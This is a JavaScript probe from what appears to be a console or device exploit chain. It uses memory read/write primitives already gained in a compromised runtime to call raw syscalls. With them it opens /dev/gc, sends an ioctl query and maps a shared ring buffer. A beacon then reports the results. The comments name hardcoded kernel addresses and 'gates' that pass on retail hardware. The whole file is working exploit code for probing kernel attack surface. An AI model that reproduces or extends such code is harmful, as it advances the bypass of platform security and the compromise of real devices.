// probe283 — /dev/gc is open; test an ioctl query and the ring mmap.
// The open gate's predicates (incl. 808116b0) passed on retail, so the ioctl
// gate and d_mmap (0x8092e740) may pass too.
//   ioctl(gc, 0x4004813e, out4)   (query branch at 0x8092501d)
//   mmap(0, 0x4000, RW, SHARED, gc, 0)  -> ring window?
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P283_path = 0, P283_out = 0;
let P283_fd = -1, P283_ioctl = -2, P283_mmap = -2, P283_errno = -2;

function P283_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P283_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P283_path = P283_str('/dev/gc');
  P283_out = malloc(0x10);
  for (let i = 0; i < 0x10; i++) write8(P283_out + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P283_path, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P283_prev(1);
  P283_fd = fdN === null ? -1 : Number(fdN);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [P283_fd, 0x4004813e, P283_out], tag: 'ioctlQ' },
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x4000, 3, 1, P283_fd, 0], tag: 'mmap' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ghi = (idx) => stage_view.getUint32(0xc000 + idx * 8 + 4, true) | 0;
  P283_ioctl = g(1); P283_mmap = g(2);
  const eptr = ghi(3) * 4294967296 + (g(3) >>> 0);
  try { P283_errno = read_uint32(read_memory(eptr, 4, 'P283_E'), 0); } catch (e) { P283_errno = -3; }
  let out = '';
  for (let i = 0; i < 8; i++) out += ('0' + stage_view.getUint8(P283_out - base + i).toString(16)).slice(-2);
  beacon('P283', `fd=${P283_fd}|ioctl=${P283_ioctl}|out=${out}|mmap=0x${P283_mmap.toString(16)}|errno=${P283_errno}`);
}
